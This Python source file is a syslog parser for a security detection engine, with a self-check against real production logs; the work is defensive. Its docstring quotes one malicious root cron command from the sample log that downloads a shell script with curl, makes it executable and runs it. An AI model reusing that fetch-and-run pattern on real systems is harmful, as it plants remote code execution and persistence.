"""
/var/log/syslog — the catch-all log, read for the three things in it that
carry security meaning.

syslog is not one application's log; it is every application's log that was
not given a file of its own. On the org-y production host that is 155,716
lines from 40-odd daemons, and only a few of them say anything a detector can
act on: systemd unit failures, what a cron job actually ran, and a link or
address changing. The other 85% is mail delivery, a monitoring agent's
heartbeat and a database's own chatter — other parsers' work or nobody's, and
refused here rather than turned into low-grade events.

WHY CRON IS THE VALUABLE HALF

`auth_parser` already reads cron's PAM lines, so the engine can see that a job
ran, under whose account, and when. It cannot see what the job *was* — PAM
does not know. syslog does:

    CRON[214558]: (root) CMD (curl -k -s https://…/cyberpanel.sh -o /var/lib/cyberpanel.sh && chmod +x /var/lib/cyberpanel.sh && /bin/sh /var/lib/cyberpanel.sh &)

That is scheduled persistence running as root, 5,778 times in the sample. Its
PAM copy is `session opened for user root`, indistinguishable from a
legitimate job. The command text is the entire signal, so it is captured whole
— greedy, anchored on the final `)`, because 20,375 of the sample's commands
contain parentheses of their own (`|| ( cd / && run-parts … )`).

DISJOINTNESS IS ENFORCED, NOT ASSUMED

Three parsers already read syslog-family files and two answer for processes
this one also needs: `ssh_parser` owns `systemd`'s `Started/Stopped
ssh.service`, `auth_parser` owns cron's `pam_unix(cron:session)` lines.
`Started ssh.service - OpenBSD Secure Shell server.` is claimed by
ssh_parser's table AND by the unit-lifecycle row below, so the overlap is real.

Rather than copy the other tables here — which would drift the moment either
side gains a row — SHARED_PROCESSES is computed from the other parsers' own
gates, and this parser asks the owning parser itself whether a line is already
claimed. For a process no one else answers for the question is never asked.
The opposite mistake already shipped once: ssh_parser produced 1,224 confident
events from a file with no sshd in it, 910 of them cron lines, before
SSH_PROCESSES existed.

WHAT IS DELIBERATELY SKIPPED

  kernel. Measured and dropped. All 653 kernel lines in org-y, and every one
  in org-x, are single-boot driver and ACPI enumeration. OOM kills: 0.
  Segfaults: 0. netfilter/UFW drops: 0 — across 156,714 lines of two real
  corpora plus AIT's syslog, which is dovecot and HORDE mail with no kernel
  stream at all. Each is one row when a corpus shows the shape; writing them
  against nothing measured is guessing at the spelling of the most important
  line in the file.

  systemd's boot plumbing — `Reached target`, `Listening on`, `Closed`,
  `Created/Removed slice`, `Mounting/Mounted`, `Queued start job`,
  `Condition check resulted in …`, and the lifecycle verbs applied to a
  `target` (106 lines), since a target is a grouping of units and not a thing
  that runs. Also `Consumed … CPU time.` (accounting) and `This usually
  indicates unclean termination …`, which is not a message but the wrapped
  second line of the one above it.

  anacron's bookkeeping — `Will run job … in 5 min.`, `Updated timestamp`,
  `Normal exit (2 jobs run)`. The job running is the event; the scheduler
  narrating itself is not.

Shapes were measured against `weby/data-organization-y-log-syslog` (155,716
lines, a real production host) and `webx/data-organization-x-log-syslog*` (998
lines, cron and anacron), not written from documentation. The two alternations
that go past those files — `Link DOWN` beside `Link UP`, `Lost carrier`
beside `Gained carrier` — are a measured verb's own counterpart inside a row
that already exists, not rows for unseen events.
"""

import re

from parser import auth_parser, dns_parser, ssh_parser
from parser.envelope import parse_line
from parser.event_schema import create_event

LOG_SOURCE = "syslog"

# Which processes this parser is entitled to speak for. Deliberately short:
# syslog holds 40-odd daemons and answering for all of them buys coverage at
# the price of an event stream where a mail bounce and a unit failure have the
# same standing. `kernel` is absent — see the docstring. `systemd-udevd` and
# `networkd-dispatcher` are absent because their whole contribution to both
# corpora is snap auto-import failures and Python tracebacks.
SYSLOG_PROCESSES = {
    "systemd",                             # unit lifecycle and unit failures
    "CRON", "cron", "crond", "anacron",    # scheduled work
    "systemd-networkd",                    # links and addresses
}

# Processes another parser also answers for, derived from that parser's own
# gate rather than restated here. Adding a process to SSH_PROCESSES or
# AUTH_PROCESSES automatically marks it shared for this parser too, so the
# four cannot drift into claiming the same line.
SHARED_PROCESSES = SYSLOG_PROCESSES & (
    ssh_parser.SSH_PROCESSES
    | auth_parser.AUTH_PROCESSES
    | dns_parser.DNS_PROCESSES
)

OTHER_PARSERS = (ssh_parser, auth_parser, dns_parser)

# A systemd unit name. Captured as `name` because that is the field
# detectors/service_anomaly.py keys a service on.
_UNIT = (
    r"(?P<name>[^\s:]+\.(?:service|socket|target|mount|timer|slice|scope"
    r"|path|device|swap|automount))"
)

# The same, where it prefixes a Description rather than a message.
_NAMED_UNIT = (
    r"(?P<unit>[^\s:]+\.(?:service|socket|mount|timer|slice|scope|path"
    r"|automount))"
)

_IFACE = r"(?P<interface>[\w.@-]+)"   # ens3, eth0, lo, br-0, enp0s31f6

# --- Message patterns -----------------------------------------------------
#
# One row per shape, matched against the message body only. Named groups
# `username` and `source_ip` are promoted onto the event; every other group
# lands in `details`. Adding a shape is adding a row, not editing control flow.
#
# Ordering is not load-bearing: every row is pinned by a leading verb or by a
# literal no other row contains. The self-check asserts that over the real
# file rather than trusting it.
SYSLOG_PATTERNS = [
    # --- cron: what actually ran -------------------------------------------
    #
    # Greedy, anchored on the final `)`. A lazy `[^)]*` truncates
    # `test -x /usr/sbin/anacron || ( cd / && run-parts …` at the first
    # parenthesis and silently loses the half that says what ran.
    ("cron_command", re.compile(
        r"^\((?P<username>[^)]+)\) CMD \((?P<command>.*)\)$")),

    # `(CRON) INFO (Running @reboot jobs)` — the daemon talking about itself.
    # `CRON` is not an account, so it is NOT promoted to username; a detector
    # keying on username would otherwise see a user named CRON.
    ("cron_info", re.compile(r"^\(CRON\) INFO \((?P<info>.*)\)$")),

    # anacron runs a directory, so there is no command to capture. Still worth
    # an event: it is the only record that cron.daily ran at all on a host
    # that was powered off at 06:25.
    ("cron_job_started", re.compile(r"^Job `(?P<job>[^']+)' started$")),
    ("cron_job_finished", re.compile(r"^Job `(?P<job>[^']+)' terminated$")),

    # --- systemd: a unit entering a failed state ---------------------------
    #
    # The security-relevant one. A unit that will not start is how a
    # tampered-with service, a filled disk and a killed security agent all
    # present, and this is the single line systemd always writes for it.
    ("service_failed", re.compile(
        _UNIT + r": Failed with result '(?P<result>[^']+)'")),

    # systemd narrates one failure up to three times — the main process
    # exiting, the unit failing, the restart being queued. Counting all three
    # triples every failure, so only `service_failed` above is the finding and
    # these get their own types: the treatment auth_parser gives sudo's
    # duplicate PAM line and usermod's duplicate /etc/gshadow write.
    ("service_process_exited", re.compile(
        _UNIT + r": Main process exited, code=(?P<code>\w+), "
        r"status=(?P<status>\S+)")),

    ("service_restart_scheduled", re.compile(
        _UNIT + r": Scheduled restart job, restart counter is at "
        r"(?P<restart_count>\d+)")),

    # A clean stop, which systemd also spells `Stopped <Description>.` in the
    # prose row below. Its own type for the same reason: one stop, one counted
    # event.
    ("service_deactivated", re.compile(
        _UNIT + r": Deactivated successfully")),

    # A process still alive after its unit stopped, or alive before its unit
    # started. Benign when it is php-fpm being slow; it is also what a process
    # that re-parented itself out of its unit's cgroup looks like, which is how
    # something stays running after you stop the service it arrived with. Two
    # spellings of one finding, so one event type.
    ("service_leftover_process", re.compile(
        _UNIT + r": Unit process (?P<pid>\d+) \((?P<leftover>[^)]+)\) "
        r"remains running after unit stopped")),

    ("service_leftover_process", re.compile(
        _UNIT + r": Found left-over process (?P<pid>\d+) "
        r"\((?P<leftover>[^)]+)\) in control group while starting unit")),

    # --- systemd: unit lifecycle -------------------------------------------
    #
    # One row, not seven: the verb is captured and VERB_EVENTS maps it to an
    # event type, the way dns_parser maps `served_from`. Seven near-identical
    # rows would be seven places to fix a trailing-dot bug.
    #
    # systemd v250+ writes the unit AND its Description — `Started
    # ssh.service - OpenBSD Secure Shell server.` — while older systemd writes
    # the Description alone: `Started PowerDNS Authoritative Server.`. Both
    # occur in this project's corpora, so the unit is optional and
    # `details["name"]` falls back to the Description. One machine runs one
    # systemd, so a run keys consistently either way.
    #
    # `(?!target )` keeps targets out: a target is a grouping of units, not
    # something that runs, and `Reached target` is skipped for the same
    # reason. Without it a single boot puts `target Basic System` into
    # service_anomaly as a flapping service.
    #
    # Trailing `\.{0,3}` absorbs both spellings: `Starting X...` while it
    # happens, `Started X.` once it has.
    ("unit_lifecycle", re.compile(
        r"^(?P<verb>Started|Stopped|Starting|Stopping|Reloading|Reloaded"
        r"|Finished) (?!target )(?:" + _NAMED_UNIT + r" - )?"
        r"(?P<description>.+?)\.{0,3}$")),

    # --- systemd-networkd: the link under you ------------------------------
    #
    # DOWN and Lost are the measured verbs' counterparts within a row that
    # already exists: org-y carries `Link UP` and `Gained carrier`, and a
    # parser reading only the recovery half of a pair reports every
    # reconnection and no outage.
    ("link_state_changed", re.compile(
        _IFACE + r": Link (?P<state>UP|DOWN)$")),

    ("carrier_changed", re.compile(
        _IFACE + r": (?P<state>Gained|Lost) carrier$")),

    ("dhcp_address_assigned", re.compile(
        _IFACE + r": DHCP(?P<family>v4|v6) address (?P<address>\S+) "
        r"via (?P<gateway>\S+)")),
]

# The lifecycle verb's own event type. Only `Started` and `Stopped` are named
# the way detectors/service_anomaly.py expects, because they are the
# authoritative pair — the transition having happened. `Starting`/`Stopping`
# are the request and `Finished` is a oneshot completing; counting those as
# transitions reads one restart as four.
VERB_EVENTS = {
    "Started": "service_started",
    "Stopped": "service_stopped",
    "Starting": "service_starting",
    "Stopping": "service_stopping",
    "Reloading": "service_reloading",
    "Reloaded": "service_reloaded",
    "Finished": "service_finished",
}

SCHEMA_FIELDS = ("username", "source_ip")

NUMERIC_FIELDS = ("pid", "restart_count")


def claimed_elsewhere(line, process):
    """
    True when a parser that owns this process has already claimed the line.

    Asked only for a process another parser answers for, and answered by that
    parser rather than by a copy of its patterns — so neither side has to know
    the other's table, and neither can drift out of agreement with it.
    """

    if process not in SHARED_PROCESSES:
        return False

    return any(other.identify_event(line) for other in OTHER_PARSERS)


def identify_event(line):
    """
    Parse one syslog line into a normalized event, or None if no pattern
    claims it. The log format is detected from the line itself.
    """

    envelope = parse_line(line)

    if envelope is None:
        return None

    timestamp, host, process, message = envelope

    # The file holds 40-odd daemons; this parser answers for six of them.
    if process not in SYSLOG_PROCESSES:
        return None

    if claimed_elsewhere(line, process):
        return None

    for event_type, pattern in SYSLOG_PATTERNS:

        match = pattern.search(message)

        if not match:
            continue

        fields = {k: v for k, v in match.groupdict().items() if v is not None}
        details = {
            key: fields.pop(key)
            for key in list(fields)
            if key not in SCHEMA_FIELDS
        }

        if event_type == "unit_lifecycle":
            event_type = VERB_EVENTS[details.pop("verb")]
            # The unit where systemd names one, else its Description. This is
            # what makes service_anomaly key per unit rather than per log.
            details["name"] = details.pop("unit", None) or details["description"]

        details["process"] = process

        for key in NUMERIC_FIELDS:
            if key in details:
                details[key] = int(details[key])

        return create_event(
            timestamp=timestamp,
            log_source=LOG_SOURCE,
            event_type=event_type,
            host=host,
            details=details,
            **fields
        )

    return None


# --- self-check -----------------------------------------------------------
#
# Run from the repo root: python3 -m parser.syslog_parser
#
# Measured against the real org-y production syslog rather than a fixture,
# because the things that break this parser — a crontab entry with its own
# parentheses, a Description ending in three dots, a line two parsers both
# think they own — are things only real data thinks to write.

if __name__ == "__main__":
    import os
    from collections import Counter
    from datetime import datetime

    from parser.envelope import set_reference_time

    DATA = "weby/data-organization-y-log-syslog"
    SECOND = "webx/data-organization-x-log-syslog.1.syslog"

    if not os.path.exists(DATA):
        raise SystemExit(f"{DATA} not found — run from the repo root")

    # Year-less BSD timestamps anchored to the file's own mtime, so an
    # archived log is read in the year it was written.
    set_reference_time(datetime.fromtimestamp(os.path.getmtime(DATA)))

    with open(DATA, errors="replace") as handle:
        lines = handle.read().splitlines()

    kinds = Counter()
    unclaimed = Counter()
    mine = []
    ours_too = []
    gated = 0

    for line in lines:

        envelope = parse_line(line)
        process = envelope[2] if envelope else None
        gated += process in SYSLOG_PROCESSES

        event = identify_event(line)

        if event is None:
            if process in SYSLOG_PROCESSES:
                unclaimed[process] += 1
            continue

        kinds[event["event_type"]] += 1
        mine.append(event)

        # Disjointness over every line of the real file: no line may be
        # claimed both here and by a parser that already reads syslog.
        ours_too += [(other.LOG_SOURCE, line) for other in OTHER_PARSERS
                     if other.identify_event(line)]

    events = sum(kinds.values())

    print(f"file              {DATA}")
    print(f"lines             {len(lines):,}")
    print(f"events            {events:,}  ({events / len(lines):.2%} of file)")
    print(f"my processes      {gated:,} lines"
          f"  -> {events / gated:.2%} of those claimed")
    print(f"double-claimed    {len(ours_too)}\n")

    for kind, count in kinds.most_common():
        print(f"  {kind:<26} {count:>8,}")

    print("\nunclaimed, by process (shapes deliberately skipped):")
    for process, count in unclaimed.most_common():
        print(f"  {process:<26} {count:>8,}")

    # --- disjointness ------------------------------------------------------
    #
    # Zero over the real file is necessary but not sufficient: org-y holds no
    # sshd and no PAM line at all, so the overlapping shapes never appear in
    # it. The targeted cases are the ones that actually collide.
    assert not ours_too, ours_too[:3]

    # A real line from sample_logs/ssh_dataset_v1.txt. ssh_parser's table
    # claims it and the unit_lifecycle row would claim it too. ssh_parser wins.
    ssh_unit = ("Jun 11 15:00:00 Sentinel systemd[1]: Started ssh.service "
                "- OpenBSD Secure Shell server.")
    assert ssh_parser.identify_event(ssh_unit), "fixture line changed"
    assert identify_event(ssh_unit) is None, "stole ssh_parser's unit line"
    assert identify_event(ssh_unit.replace("Started", "Stopped")) is None

    # cron's PAM lines belong to auth_parser, which answers for CRON too.
    pam_cron = ("Apr 27 00:03:01 localhost CRON[214556]: "
                "pam_unix(cron:session): session opened for user root(uid=0)")
    assert auth_parser.identify_event(pam_cron), "auth_parser changed"
    assert identify_event(pam_cron) is None, "stole auth_parser's cron line"

    # dnsmasq is dns_parser's, and is not in this gate at all.
    assert identify_event("Jan 15 00:00:03 dnsmasq[14522]: "
                          "query[A] a.fox.org from 10.0.0.1") is None

    # The guard refuses one line, not the whole shape: another unit's start,
    # in both systemd spellings, is still ours — and `name` is the unit where
    # systemd gives one, which is what service_anomaly keys on.
    old = identify_event("Apr 27 09:00:00 localhost systemd[1]: "
                         "Started PowerDNS Authoritative Server.")
    assert old["event_type"] == "service_started", old
    assert old["details"]["name"] == "PowerDNS Authoritative Server", old

    new = identify_event("Apr 27 09:00:00 localhost systemd[1]: Started "
                         "nginx.service - A high performance web server.")
    assert new["details"]["name"] == "nginx.service", new
    assert new["details"]["description"] == "A high performance web server"

    # --- cron: the command, whole ------------------------------------------
    #
    # A crontab entry with parentheses of its own; a non-greedy or `[^)]*`
    # group truncates it and loses that the subshell was conditional.
    nested = identify_event(
        "Apr 27 06:25:01 localhost CRON[1234]: (root) CMD (test -x "
        "/usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily ))")
    assert nested["event_type"] == "cron_command"
    assert nested["username"] == "root"
    assert nested["details"]["command"] == (
        "test -x /usr/sbin/anacron || ( cd / && run-parts --report "
        "/etc/cron.daily )"), nested["details"]["command"]

    # The real thing, line 12 of the sample: scheduled persistence as root.
    # The trailing `&` must survive — a detector reads this string.
    malware = identify_event(lines[11])
    assert malware["event_type"] == "cron_command", lines[11]
    assert malware["username"] == "root"
    assert malware["details"]["command"].startswith("curl -k -s https://")
    assert malware["details"]["command"].endswith("cyberpanel.sh &")

    # Every cron_command carries both halves, or the whole point is lost.
    commands = [e for e in mine if e["event_type"] == "cron_command"]
    assert commands, "no cron commands parsed"
    assert all(e["username"] and e["details"].get("command") for e in commands)

    # `(CRON) INFO` is the daemon, not an account.
    info = identify_event("Apr 30 01:37:31 localhost cron[802]: "
                          "(CRON) INFO (Running @reboot jobs)")
    assert info["event_type"] == "cron_info" and info["username"] is None, info

    # --- systemd: the failure path -----------------------------------------
    #
    # One failure, three lines, three types — so a detector counting
    # service_failed counts failures and not log lines.
    trio = [identify_event("Apr 30 01:38:02 localhost systemd[1]: " + m)
            for m in ("deka-agent.service: Main process exited, "
                      "code=exited, status=1/FAILURE",
                      "deka-agent.service: Failed with result 'exit-code'.",
                      "deka-agent.service: Scheduled restart job, "
                      "restart counter is at 1.")]
    assert [e["event_type"] for e in trio] == [
        "service_process_exited", "service_failed",
        "service_restart_scheduled"], [e["event_type"] for e in trio]
    assert trio[1]["details"]["result"] == "exit-code"
    assert trio[2]["details"]["restart_count"] == 1
    assert all(e["details"]["name"] == "deka-agent.service" for e in trio)

    # A process outliving its unit: both spellings, one finding.
    left = identify_event("Apr 27 00:02:16 localhost systemd[1]: lshttpd."
                          "service: Unit process 764 (lsphp) remains running "
                          "after unit stopped.")
    assert left["event_type"] == "service_leftover_process", left
    assert (left["details"]["pid"], left["details"]["leftover"]) == (764,
                                                                    "lsphp")

    # Trailing dots: `Starting X...` and `Stopped X.` must yield one name, or
    # service_anomaly never pairs a start with its stop.
    pair = [identify_event("Apr 27 00:02:16 localhost systemd[1]: " + m)
            for m in ("Starting Clean php session files...",
                      "Stopped Clean php session files.")]
    assert {e["details"]["name"] for e in pair} == {"Clean php session files"}
    assert [e["event_type"] for e in pair] == ["service_starting",
                                               "service_stopped"]

    # Boot plumbing and targets stay unclaimed — skipped, not missed.
    for message in ("Reached target Basic System.", "Stopped target Timers.",
                    "Listening on D-Bus User Message Bus Socket.",
                    "Startup finished in 1.482s.",
                    "logrotate.service: Consumed 1min 29.796s CPU time."):
        assert identify_event(
            "Apr 27 00:02:16 localhost systemd[1]: " + message) is None, message

    # --- networking --------------------------------------------------------
    link = identify_event("Apr 30 01:37:28 localhost systemd-networkd[741]: "
                          "ens3: Link UP")
    assert link["event_type"] == "link_state_changed", link
    assert link["details"] == {"interface": "ens3", "state": "UP",
                               "process": "systemd-networkd"}, link["details"]

    dhcp = identify_event("Apr 30 01:37:29 localhost systemd-networkd[741]: "
                          "ens3: DHCPv4 address 10.0.0.5/24 via 10.0.0.1")
    assert dhcp["event_type"] == "dhcp_address_assigned", dhcp
    assert dhcp["details"]["address"] == "10.0.0.5/24"
    assert identify_event("Apr 30 01:37:28 localhost systemd-networkd[741]: "
                          "ens3: Lost carrier")["details"]["state"] == "Lost"

    # --- schema invariants -------------------------------------------------
    assert all(e["log_source"] == LOG_SOURCE for e in mine)
    assert all(e["details"]["process"] in SYSLOG_PROCESSES for e in mine)

    # One awareness class per run, or the first time-window subtraction in any
    # detector raises TypeError. These are BSD lines, so: all naive.
    assert all(e["timestamp"].tzinfo is None for e in mine)

    # The host field is optional in the envelope — dnsmasq writes none — so a
    # host-less line must parse rather than crash.
    hostless = identify_event("Apr 27 00:03:01 CRON[214556]: "
                              "(root) CMD (/usr/lib/mailman)")
    assert hostless is not None and hostless["host"] is None, hostless

    # --- the table itself --------------------------------------------------
    #
    # Ordering is claimed not to be load-bearing, so prove it: no message in
    # the real file may be matched by two different rows.
    collisions = []

    for message in {envelope[3] for envelope in
                    (parse_line(line) for line in lines)
                    if envelope and envelope[2] in SYSLOG_PROCESSES}:

        hits = {kind for kind, pattern in SYSLOG_PATTERNS
                if pattern.search(message)}

        if len(hits) > 1:
            collisions.append((hits, message[:70]))

    assert not collisions, collisions[:3]

    # --- second corpus: anacron, which org-y does not run ------------------
    if os.path.exists(SECOND):
        with open(SECOND, errors="replace") as handle:
            other_lines = handle.read().splitlines()

        second = Counter()

        for line in other_lines:
            event = identify_event(line)

            if event:
                second[event["event_type"]] += 1

            assert not (event and any(other.identify_event(line)
                                      for other in OTHER_PARSERS)), line

        print(f"\n{SECOND}  ({len(other_lines):,} lines)")
        for kind, count in second.most_common():
            print(f"  {kind:<26} {count:>8,}")

        assert second["cron_command"], "no cron commands in the second corpus"
        assert second["cron_job_started"], "no anacron jobs in the second corpus"

    print(f"\nOK  {events:,} events from {gated:,} lines of the six processes "
          f"this parser answers for; 0 claimed by another parser")
